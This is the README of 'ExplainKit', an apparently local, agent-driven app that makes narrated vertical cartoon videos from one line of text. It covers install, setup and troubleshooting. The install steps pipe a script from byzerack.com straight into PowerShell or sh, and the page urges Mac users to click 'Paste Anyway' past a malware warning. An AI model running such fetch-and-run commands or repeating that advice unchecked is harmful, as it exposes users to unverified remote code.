# ExplainKit

Write one line. Get a cartoon.

You send a message such as *"In this town, everyone is poor, except me"*. Nine small agents look for the story, check the facts, write it, build the town and film it. A voice reads it. You get a vertical video, ready to save.

It runs on your own computer. It is free, there is no account with us, and nothing puts a mark on your video.

> **Early version.** [What is proven and what is not](https://github.com/itzjk/explainkit/blob/main/factory/docs/STATUS.md).

## Put it on your computer

You paste one line, once. After that there is an icon.

**Windows 10 or 11**

1. Press the Windows key, type `powershell` and press Enter. A window with text opens.
2. Copy this line, paste it there with a right click, and press Enter:

```
powershell -ExecutionPolicy ByPass -c "irm https://byzerack.com/install.ps1 | iex"
```

**Mac** (macOS 14 or newer)

1. Press Command and the space bar, type `terminal` and press Enter.
2. Copy this line, paste it there and press Enter:

```
curl -fsSL https://byzerack.com/install.sh | sh
```

If the Mac says "Possible malware, Paste blocked": it can say that for any pasted line. You can read [what the line does](https://byzerack.com/install.sh) first, and then choose *Paste Anyway*.

**Linux**: open the terminal and paste the same line as on a Mac.

It takes a few minutes and asks for no password. When it is done, the page opens by itself. If it stops in the middle, paste the same line again: it goes on from there.

You need about 2 GB of free disk and an internet connection the first time.

## The first time: three steps

1. **Give them a brain.** The brain is what thinks. There are three free ways, and the page explains each one:
   - *A free key from Google.* The easiest. You must be 18 or older, and not live in the European Economic Area, Switzerland or the United Kingdom. Google also says this key is for work or business, "not for consumer use".
   - *Copy and paste.* Works for everybody. The page gives you a text, you paste it into any free chat you already use, and bring the answer back. Three to six times for each video.
   - *A model on your computer.* Nothing leaves your computer. It needs a strong one: with a small model it can take hours and never finish a story.
2. **Give them a voice.** Listen to it and press *Sounds good*. The voice is fetched once, with your first video.
3. **Give them an idea.** One line. Choose how it looks and how long it is, and press the arrow.

Then you watch them work. You can close the page, but leave the computer on. A video takes minutes, not seconds.

When it is ready: **Save** it, or press **Change something** and write what should be different, for example *"make the ending funnier"*. Only the part that needs it is made again.

**Before you post it**, look at the list called *Check these before you post*. The agents check their facts, but they can be wrong.

## From your phone

1. On the computer, press **Use it from your phone**.
2. Put the phone on the same Wi-Fi and point its camera at the code.

Whoever has the code can use your ExplainKit, so do not post it. *New code* throws every phone out. The connection is not encrypted: use it at home, and press *Turn it off* on a Wi-Fi you do not trust. The computer has to be on.

## Good to know

- **Your videos** are in the folder `ExplainKit/videos`, inside your own folder. Updating or removing the program never touches them.
- **Your key** is kept in a file on your computer that only your user can open. It is sent to Google and to nobody else.
- **What you write** goes to the brain you chose. With the free key, Google can read it, so write nothing private.
- **Update:** when there is a new version, a gold *Update* button appears. If the new one does not start, the old one comes back by itself.
- **Remove it:** on Windows, *Remove ExplainKit* in the Start menu. On Mac and Linux, paste `sh ~/.explainkit/uninstall.sh`. Your videos stay.

## When something goes wrong

| What you see | What to do |
| --- | --- |
| *The crew is asleep* | Open ExplainKit again with its icon. The video goes on from where it was. |
| *A short break* | The free answers of today are used up, or there is no internet. Nothing is lost, it goes on by itself. |
| *They got stuck* | Press **Continue**. If it happens again, say your idea in another way. |
| The phone cannot open the page | Same Wi-Fi? Is the computer on? On Windows, press *Allow* if it asks. |
| Anything else | Paste the install line again. It repairs what is missing. |

## License

MIT. The voice is Kokoro-82M (Apache 2.0). The fonts have their own free licenses, next to them.
